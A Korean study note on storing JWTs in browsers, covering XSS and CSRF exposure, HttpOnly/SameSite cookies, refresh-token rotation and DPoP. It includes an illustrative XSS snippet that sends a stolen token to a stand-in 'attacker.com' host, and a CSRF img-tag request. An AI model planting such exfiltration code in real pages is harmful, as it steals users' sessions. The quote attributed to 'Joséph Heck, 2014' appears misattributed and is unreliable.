---
유형: 개념
주제: Network
상태: 완료
tags:
  - JWT
  - 쿠키와세션
  - 웹보안
---
## 먼저 — [[JWT]]는 암호화된 쿠키가 아니다

이 오해를 먼저 짚고 가야 한다.

```
쿠키:     상태를 저장하는 "장소" (브라우저 저장 메커니즘)
JWT:      상태를 서명된 형태로 담는 "형식" (데이터 포맷)
```

둘은 다른 레이어의 개념이다. JWT를 **쿠키에 저장할 수도 있고**, `localStorage`에 저장할 수도 있다. JWT는 어디에 저장하든 JWT다.

그리고 JWT는 기본적으로 **암호화되지 않는다.** 서명(Signature)만 된다.

```
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VySWQiOjF9.abc123
        │                     │                │
     Header               Payload           Signature
   (Base64 인코딩)       (Base64 인코딩)    (서버만 검증 가능)
        
// Payload를 Base64 디코딩하면 누구나 읽을 수 있음
{"userId": 1, "role": "ADMIN", "exp": 1714176000}
```

Base64는 암호화가 아니다. 누구나 디코딩할 수 있다. JWT가 보장하는 것은 **"이 내용이 서버가 발급한 것임을 위조할 수 없다"** 는 무결성이지, 내용의 기밀성이 아니다.

> RFC 7519, Section 1: _"JWTs represent a set of claims as a JSON object that is encoded in a JWS and/or JWE structure. This JSON object is the JWT Claims Set."_ (JWT는 JWS 및/또는 JWE 구조로 인코딩된 JSON 객체로 클레임 집합을 표현한다. — JWE를 써야 암호화, 기본 JWT는 JWS로 서명만 함)

---

## 1. Problem First

### JWT를 어디에 저장하느냐가 왜 중요한가

JWT를 발급받으면 브라우저 어딘가에 저장해야 다음 요청에 쓸 수 있다. 그런데 저장 위치마다 **공격 벡터가 다르다.**

웹의 두 가지 대표 공격:

```
XSS (Cross-Site Scripting):
공격자가 페이지에 악성 JS를 심어 브라우저에서 실행
→ JS로 접근 가능한 저장소의 토큰을 탈취

CSRF (Cross-Site Request Forgery):
공격자 사이트에서 피해자 브라우저를 이용해 요청을 위조
→ 브라우저가 자동으로 첨부하는 쿠키를 악용
```

저장 위치에 따라 어떤 공격에 노출되는지가 달라진다. 이것이 저장 방식 선택의 핵심이다.

---

## 2. Mechanics

### 2-1. 저장 위치 세 가지

브라우저에서 JWT를 저장할 수 있는 곳은 크게 세 가지다.

```
브라우저
├── 메모리 (JS 변수)          ← JS 접근 O / 탭 닫으면 소멸
├── localStorage              ← JS 접근 O / 영구 저장
└── 쿠키                      ← 속성에 따라 JS 접근 제어 가능
      ├── HttpOnly 쿠키        ← JS 접근 X
      └── 일반 쿠키            ← JS 접근 O
```

---

### 2-2. localStorage / sessionStorage

```javascript
// 로그인 후 JWT 저장
localStorage.setItem('access_token', jwtToken);

// 이후 요청마다 직접 꺼내서 헤더에 붙임
const token = localStorage.getItem('access_token');
fetch('/api/cart', {
  headers: { 'Authorization': `Bearer ${token}` }
});
```

**XSS에 완전히 노출된다.**

```javascript
// 공격자가 XSS로 심은 코드 한 줄이면 끝
const stolen = localStorage.getItem('access_token');
fetch('https://attacker.com/steal?token=' + stolen);
```

`localStorage`는 같은 오리진(origin)의 모든 JS가 접근할 수 있다. 내 코드든, 공격자가 심은 코드든, npm 패키지 안에 숨어있는 코드든 구분하지 않는다.

반면 CSRF는 `Authorization` 헤더를 브라우저가 자동으로 붙이지 않으므로 **CSRF에는 안전하다.**

|      | localStorage        |
| ---- | ------------------- |
| XSS  | 취약 (JS로 직접 접근)      |
| CSRF | 안전 (브라우저 자동 전송 안 함) |
| 영속성  | 탭/브라우저 닫아도 유지       |

---

### 2-3. 메모리 (JS 변수)

```javascript
// 모듈 스코프나 클로저에 저장
let accessToken = null;

async function login(credentials) {
  const response = await fetch('/api/login', { ... });
  accessToken = response.token; // 메모리에만 존재
}

async function getCart() {
  fetch('/api/cart', {
    headers: { 'Authorization': `Bearer ${accessToken}` }
  });
}
```

**XSS에 가장 강하다.** 공격자가 `localStorage`처럼 단순히 꺼낼 방법이 없다. 공격자 스크립트가 `accessToken` 변수를 알 수 없기 때문이다 (클로저/모듈 스코프로 보호 시).

**치명적 단점: 탭을 닫으면 사라진다.**

새로고침, 탭 닫기, 브라우저 종료 시 토큰이 소멸한다. 매번 다시 로그인해야 한다는 뜻이다. 실무에서 단독으로 쓰기 어렵고, Refresh Token과 조합한다.

| |메모리|
|---|---|
|XSS|가장 강함 (직접 접근 불가)|
|CSRF|안전|
|영속성|없음 (새로고침 시 소멸)|

---

### 2-4. HttpOnly 쿠키 — 실무에서 가장 많이 쓰이는 방식

```
서버가 Set-Cookie로 발급:

HTTP/1.1 200 OK
Set-Cookie: access_token=eyJ...; HttpOnly; Secure; SameSite=Strict; Max-Age=900
            │                                       │        │                           │              │
            JWT 값                     JS접근X   HTTPS만    CSRF방어      15분 만료
```

**`HttpOnly` 플래그가 핵심이다.**

```javascript
// HttpOnly 쿠키는 JS에서 접근 자체가 안 됨
document.cookie; // access_token이 보이지 않음
localStorage;    // 여기도 없음

// 공격자가 XSS로 심어도
document.cookie; // 빈 값 — HttpOnly 쿠키는 JS에 노출 안 됨
```

브라우저가 `HttpOnly` 쿠키를 JS 엔진에서 완전히 숨긴다. XSS 공격으로 탈취 불가능하다.

대신 **브라우저가 자동으로 첨부**하므로 CSRF 위협이 생긴다.

```
공격자 사이트에서:
<img src="https://mybank.com/transfer?to=attacker&amount=1000000">

피해자 브라우저:
→ 이 요청에 HttpOnly 쿠키를 자동으로 붙임
→ 서버는 인증된 요청으로 처리
```

이를 막는 것이 `SameSite` 속성이다.

```
SameSite=Strict: 다른 사이트에서 발생한 요청엔 쿠키를 첨부하지 않음
SameSite=Lax:    GET 요청(링크 클릭 등)엔 허용, POST 등에는 차단
SameSite=None:   모든 요청에 첨부 (Secure와 함께 써야 함)
```

| |HttpOnly 쿠키|
|---|---|
|XSS|안전 (JS 접근 불가)|
|CSRF|`SameSite=Strict`으로 방어 가능|
|영속성|`Max-Age`/`Expires`로 제어 가능|

---

### 2-5. 세 가지 비교 요약

```
공격 벡터 관점:

                XSS 탈취      CSRF 위조     새로고침 생존
localStorage      취약          안전           생존
메모리            안전          안전           소멸 ✗
HttpOnly 쿠키     안전          SameSite 필요   생존
```

어떤 저장소도 완벽하지 않다. **선택은 어떤 위협을 더 중요하게 보는가의 문제**다.

---

### 2-6. 실무 패턴 — Access Token + Refresh Token 분리

토큰 하나만 쓰면 만료 시간 딜레마가 생긴다.

```
만료 시간 짧게 (15분): 보안은 좋지만 15분마다 로그아웃됨
만료 시간 길게 (30일): UX는 좋지만 탈취 시 피해가 큼
```

이를 해결하는 게 **두 토큰 분리** 패턴이다.

```
Access Token:  실제 API 인증에 사용 / 만료 짧게 (15분)
Refresh Token: Access Token 재발급에만 사용 / 만료 길게 (7일~30일)
```

저장 위치를 분리하면 보안을 강화할 수 있다.

```
Access Token  → 메모리 저장
               (XSS 안전, 만료 짧으니 새로고침 시 소멸해도 Refresh로 복구)

Refresh Token → HttpOnly 쿠키 저장
               (JS 접근 불가, SameSite로 CSRF 방어)
               (재발급 엔드포인트에만 전송되도록 Path=/auth/refresh 설정)
```

```
새로고침 시 흐름:

브라우저 새로고침
→ 메모리의 Access Token 소멸
→ /auth/refresh 요청 (HttpOnly 쿠키의 Refresh Token 자동 첨부)
→ 서버: Refresh Token 검증 → 새 Access Token 발급
→ 새 Access Token 메모리에 저장
→ 사용자는 로그인 유지된 것처럼 경험
```

Spring에서의 구현 위치:

```java
@PostMapping("/auth/refresh")
public ResponseEntity<Void> refresh(
        @CookieValue("refresh_token") String refreshToken,  // HttpOnly 쿠키에서
        HttpServletResponse response) {
    
    // Refresh Token 검증
    String userId = jwtProvider.validateRefreshToken(refreshToken);
    
    // 새 Access Token 발급 — 응답 바디로 (JS가 받아서 메모리에 저장)
    String newAccessToken = jwtProvider.createAccessToken(userId);
    return ResponseEntity.ok()
        .header("X-Access-Token", newAccessToken)
        .build();
}
```

---

## 3. 공식 근거

|주장|출처|
|---|---|
|JWT는 서명이지 암호화가 아님 (기본)|RFC 7519, Section 1 — JWS(서명)와 JWE(암호화) 구분|
|HttpOnly 쿠키 정의|RFC 6265, Section 4.1.2.6 — _"The HttpOnly attribute limits the scope of the cookie to HTTP requests"_|
|SameSite 속성 정의|RFC 6265bis (draft), Section 5.3.7|
|CSRF 공격 정의 및 방어|OWASP CSRF Prevention Cheat Sheet|
|localStorage 보안 위험|OWASP HTML5 Security Cheat Sheet — _"Do not store sensitive information in localStorage"_|

---

## 4. 이 설계를 이렇게 한 이유

은탄환은 없다. 저장 방식마다 구체적으로 무엇을 잃는지:

| 방식                | 얻는 것        | 잃는 것                                |
| ----------------- | ----------- | ----------------------------------- |
| localStorage      | 구현 단순, 영속성  | XSS 한 방에 전체 탈취                      |
| 메모리               | XSS 가장 안전   | 새로고침마다 재인증 필요, Refresh Token 패턴 필수  |
| HttpOnly 쿠키       | XSS 안전, 영속성 | CSRF 고려 필요, 모바일 앱에서 쿠키 관리 복잡        |
| Access+Refresh 분리 | 보안과 UX 균형   | 구현 복잡도 증가, Refresh Token 탈취 시 장기 피해 |

---

## 5. 이어지는 개념

|순서|개념|이유|
|---|---|---|
|**1**|**XSS 공격 원리와 방어 (CSP 헤더)**|저장 방식 선택의 전제가 XSS 이해다. `Content-Security-Policy` 헤더로 XSS 자체를 막는 것이 저장소 선택보다 상위 방어선|
|**2**|**CSRF 공격 원리와 `SameSite` / CSRF Token**|HttpOnly 쿠키를 쓰면 반드시 CSRF를 고려해야 한다. Spring Security의 CSRF 방어가 내부에서 어떻게 동작하는지|
|**3**|**Spring Security JWT 필터 구현**|지금까지의 개념이 코드로 어떻게 연결되는지. `OncePerRequestFilter`로 토큰 검증하는 실제 구현|

---

# Refresh Token은 Access Token보다 훨씬 위험하다.

- 수명이 길다 (7~30일)
- 탈취되면 Access Token을 계속 재발급받을 수 있다
- 즉, Refresh Token 탈취 = 장기간 계정 장악

그러면서도 클라이언트에 저장해야 한다. 이 딜레마를 어떻게 다루는지 정리한다.

---

## 1. 저장 위치 — HttpOnly 쿠키가 사실상 표준

위 2-4의 HttpOnly 쿠키를 Refresh Token 관점에서 다시 본다.

```
Access Token  → 메모리 (수명 짧으니 새로고침 시 소멸해도 감수)
Refresh Token → HttpOnly 쿠키 (JS 접근 자체를 차단)
```

추가 속성을 모두 걸면:

```
Set-Cookie: refresh_token=eyJ...;
  HttpOnly;           // JS 접근 차단
  Secure;             // HTTPS에서만 전송
  SameSite=Strict;    // 다른 사이트 요청엔 자동 첨부 안 함
  Path=/auth/refresh; // 재발급 엔드포인트에만 전송
  Max-Age=604800;     // 7일
```

`Path=/auth/refresh` 가 중요하다. 쿠키는 기본적으로 같은 도메인의 모든 요청에 첨부된다. Path를 제한하면 `/auth/refresh` 로 가는 요청에만 Refresh Token이 실린다. 다른 API 요청에는 아예 포함되지 않아 노출 면적이 줄어든다.

---

## 2. 서버 측 관리 — Refresh Token을 저장소에 보관

여기서 중요한 전환이 있다.

Access Token은 서버에 저장하지 않는다. 서명 검증만으로 충분하기 때문이다.

**Refresh Token은 서버에도 저장한다.**

```
발급 시:
[인증 서버] → Refresh Token 생성
           → 클라이언트: HttpOnly 쿠키로 전달
           → DB/Redis: 저장 (userId와 매핑)

검증 시:
[클라이언트] → /auth/refresh 요청 + Refresh Token
[인증 서버]  → 쿠키의 토큰값을 DB/Redis에서 조회
             → 존재하고 유효하면 → Access Token 재발급
             → 없거나 폐기됐으면 → 401
```

서버에 저장하기 때문에 **즉각 무효화가 가능**하다. 이것이 Access Token과의 핵심 차이다.

```
로그아웃:     DB에서 해당 Refresh Token 삭제 → 즉시 무효화
계정 탈취 의심: DB에서 해당 userId의 모든 Refresh Token 삭제
               → 모든 기기에서 강제 로그아웃
```

---

## 3. Refresh Token Rotation — 탈취 감지

저장소에 보관하는 것만으로는 부족하다. 탈취된 Refresh Token이 사용되는 걸 어떻게 감지하는가.

**Refresh Token Rotation** 이 그 답이다.

> 재발급 요청이 올 때마다 Refresh Token도 새것으로 교체한다. 이전 토큰은 즉시 폐기.

```
정상 흐름:

클라이언트: refresh_token=A 로 재발급 요청
서버: A 검증 → Access Token 발급 + 새 refresh_token=B 발급
     DB에서 A 삭제, B 저장
클라이언트: B를 쿠키에 저장

다음 재발급:
클라이언트: refresh_token=B 로 재발급 요청
서버: B 검증 → Access Token 발급 + 새 refresh_token=C 발급
     ...
```

**탈취 감지 흐름:**

```
공격자가 refresh_token=A 탈취

정상 클라이언트: A로 재발급 → 서버가 A를 B로 교체
                              DB: A 삭제, B 저장

공격자: 탈취한 A로 재발급 시도
서버: A를 DB에서 조회 → 없음 (이미 폐기됨)
    → 이건 재사용 공격이다
    → 해당 userId의 모든 Refresh Token 폐기
    → 정상 사용자 포함 전체 로그아웃
    → 사용자가 재로그인 시 탈취 사실을 인지할 수 있음
```

정상 사용자와 공격자 중 누가 먼저 토큰을 쓰느냐의 싸움이 된다. 어느 쪽이 A를 먼저 쓰든, 나머지 한 쪽이 A를 다시 쓰려 할 때 서버가 감지한다.

> RFC 6749 (OAuth 2.0), Section 10.4: _"The authorization server MUST maintain the binding between a refresh token and the client to whom it was issued."_ (인가 서버는 Refresh Token과 그것이 발급된 클라이언트 간의 바인딩을 반드시 유지해야 한다.)

Rotation 자체는 RFC에 명시된 개념은 아니고, RFC 6819 (OAuth 2.0 위협 모델)에서 권장하는 보안 관행이다.

---

## 4. 전체 구조 요약

```
[브라우저 메모리]                [HttpOnly 쿠키]          [서버 DB/Redis]
Access Token (15분)      Refresh Token (7일)        Refresh Token 목록
      │                          │                          │
      │ API 요청마다 헤더에 포함   │ /auth/refresh 시에만     │ 재발급 시 검증
      │ 서명 검증만으로 처리       │ 자동 첨부                │ + Rotation
      │                          │                          │
      └── 만료 시 ───────────────▶ 재발급 요청 ─────────────▶ 검증 후 교체
```

---

## 결론

Refresh Token 보안은 한 가지로 해결되지 않는다. 레이어를 겹쳐서 방어한다.

|레이어|수단|막는 것|
|---|---|---|
|저장 위치|HttpOnly 쿠키|XSS로 인한 JS 탈취|
|전송 제한|Secure + Path 제한|불필요한 노출 최소화|
|서버 저장|DB/Redis 보관|즉각 무효화 가능|
|Rotation|재발급 시 토큰 교체|탈취 감지 + 재사용 차단|

그리고 이 모든 것을 해도 **물리적으로 브라우저에 저장되는 이상 완벽한 보안은 없다.** 기기 자체가 탈취되거나 브라우저 취약점이 있으면 HttpOnly 쿠키도 위험하다. 보안 설계는 "완벽하게 막는다"가 아니라 **"공격 비용을 높이고, 탈취 시 피해를 최소화하고, 감지 가능하게 만든다"** 는 방향으로 접근하는 것이다.

---

# Refresh Token 저장소는 세션 저장소와 같은가

타협은 맞다.

JWT의 본래 가치는 **"저장소 없이 서명만으로 인증"** 인데, Refresh Token을 서버에 저장하는 순간 저장소 의존이 다시 생긴다. 완전한 무상태는 아니게 된다.

이 긴장 관계를 업계가 어떻게 바라보는지, 그리고 다른 방향의 접근들을 정리한다.

---

## 1. 긴장 관계의 본질

```
JWT 본래 목표:
"저장소 없이 → 서명 검증만으로 → 어느 서버든 독립적으로 인증"

현실:
Access Token  → 무상태 ✓ (서명 검증만)
Refresh Token → 서버 저장소 필요 ✗ (무효화를 위해)

결국:
"완전한 무상태"는 이론적 이상
"Refresh Token 저장소"는 현실적 타협
```

그렇다면 왜 이 타협을 받아들이는가. 저장소 조회 빈도가 다르기 때문이다.

```
세션 방식:     모든 API 요청마다 저장소 조회
               초당 10만 요청 = 초당 10만 Redis 조회

JWT + Refresh: Access Token 유효한 동안은 저장소 조회 없음
               Refresh Token 조회는 15분에 한 번 (Access Token 만료 시에만)
               초당 10만 요청 ≠ 초당 10만 Redis 조회
```

완전한 무상태는 아니지만, **저장소 부하를 극적으로 줄이는 타협**이다.

---

## 2. 다른 방향의 접근들

### 2-1. 짧은 Access Token 단독 사용 — Refresh Token 자체를 없앤다

```
Access Token 만료를 매우 짧게 (5분) → 탈취 피해 시간 최소화
Refresh Token 없음 → 만료 시 재로그인

단점: UX가 나빠진다
      5분마다 로그인 = 실사용 불가
      
현실적 사용처:
- 금융/의료 등 보안이 극단적으로 중요한 영역
- 일회성 작업 토큰 (비밀번호 변경, 결제 확인 등)
```

---

### 2-2. 토큰 내부에 무효화 버전을 박는다 — 저장소 조회를 최소화

서버 저장소에 토큰 전체를 저장하는 대신, **사용자별 버전 숫자 하나만** 저장한다.

```json
// JWT Payload에 버전 포함
{
  "userId": 1,
  "tokenVersion": 7,
  "exp": ...
}
```

```
서버 저장소: {userId: 1, currentVersion: 7}  ← 숫자 하나만

검증 시:
1. 서명 검증 (저장소 조회 없음)
2. JWT의 tokenVersion(7) == DB의 currentVersion(7) ? ✓

강제 로그아웃:
DB에서 currentVersion을 8로 변경
→ 기존 발급된 모든 토큰의 tokenVersion(7) != currentVersion(8)
→ 전체 무효화
```

```
세션 방식:     요청마다 세션 전체 조회
Refresh 방식:  재발급 시마다 토큰 전체 조회
버전 방식:     요청마다 숫자 하나만 조회 (훨씬 가볍다)
               + 캐싱 적용 시 조회 빈도 더 감소
```

단, 이 방식도 저장소 조회가 모든 요청에 발생한다. 세션과 구조적으로 유사해진다. **JWT를 굳이 쓰는 이유가 줄어든다.**

---

### 2-3. Sender-Constrained Token — 토큰을 특정 클라이언트에 묶는다

탈취 자체의 **효용을 없애는** 방향이다.

현재 Bearer Token 방식의 문제:

```
Bearer Token:
"이 토큰을 가진 자(bearer)는 누구든 인증된다"
→ 탈취하면 그냥 쓸 수 있다
```

이를 해결하는 것이 **DPoP (Demonstrating Proof of Possession)** 이다.

```
클라이언트: 자신만의 공개키/개인키 쌍 생성
            토큰 발급 시 공개키를 서버에 등록
            → 서버는 이 공개키를 JWT에 바인딩해서 발급

API 요청 시:
Authorization: DPoP <JWT>
DPoP: <현재 요청에 대해 클라이언트 개인키로 서명한 proof>

서버 검증:
1. JWT 서명 검증
2. DPoP proof가 JWT에 바인딩된 공개키로 유효한가
3. 이 proof가 현재 요청(URL, 시각)에 대한 것인가

공격자가 JWT를 탈취해도:
→ 클라이언트의 개인키가 없으면 DPoP proof 생성 불가
→ 토큰 단독으로는 쓸 수 없음
```

> RFC 9449 (DPoP), Section 1: _"DPoP... can be used to prevent unauthorized or illegitimate parties from using leaked or stolen access tokens."_ (DPoP는 유출되거나 탈취된 액세스 토큰을 비인가된 또는 불법적인 당사자가 사용하는 것을 방지하는 데 사용될 수 있다.)

현재 OAuth 2.0 생태계에서 채택이 늘고 있는 방식이다. 단, 클라이언트가 키 쌍을 관리해야 하므로 구현 복잡도가 높다.

---

### 2-4. 세션으로 돌아간다 — JWT가 항상 답이 아니다

업계 일각에서는 아예 이렇게 말한다.

> _"Stop using JWT for sessions"_ — Joséph Heck, 2014 (보안 커뮤니티에서 널리 인용되는 글)

JWT가 유리한 상황과 세션이 유리한 상황이 명확히 다르다.

```
JWT가 유리한 상황:
- 여러 도메인/서비스가 토큰을 검증해야 하는 경우 (MSA, 서드파티 API)
- 인증 서버와 리소스 서버가 분리된 경우 (OAuth 2.0)
- 서버리스 환경 (Lambda 등 — 공유 세션 저장소 구성이 어려움)

세션이 유리한 상황:
- 단일 서비스, 단일 도메인
- 즉각적인 권한 취소가 중요한 경우 (금융, 의료)
- 팀이 JWT의 보안 복잡성을 감당하기 어려운 경우
```

---

## 3. 정리 — 무엇을 선택할 것인가

```
완전한 무상태 추구
        │
        ▼
Access Token 단독 (Refresh 없음)
→ 저장소 없음, 무효화 지연 감수, UX 희생

        │ UX 포기 못 하면
        ▼
JWT + Refresh Token (서버 저장)
→ 저장소 조회 빈도 낮춤, 완전한 무상태는 아님

        │ 탈취 위협 줄이고 싶으면
        ▼
DPoP 바인딩
→ 탈취해도 사용 불가, 구현 복잡도 높음

        │ 즉각 무효화가 핵심이면
        ▼
세션으로 회귀
→ 단순하고 명확, 저장소 부하는 감수
```

결국 이것이다.

> **JWT는 "저장소 조회를 줄이는 도구"지, "저장소를 완전히 없애는 도구"가 아니다.** 완전한 무상태와 즉각적 무효화는 근본적으로 양립하기 어렵다. 시스템의 요구사항(보안 수준, 규모, 팀 역량)에 따라 어느 지점에서 타협할지 결정하는 것이 설계다.
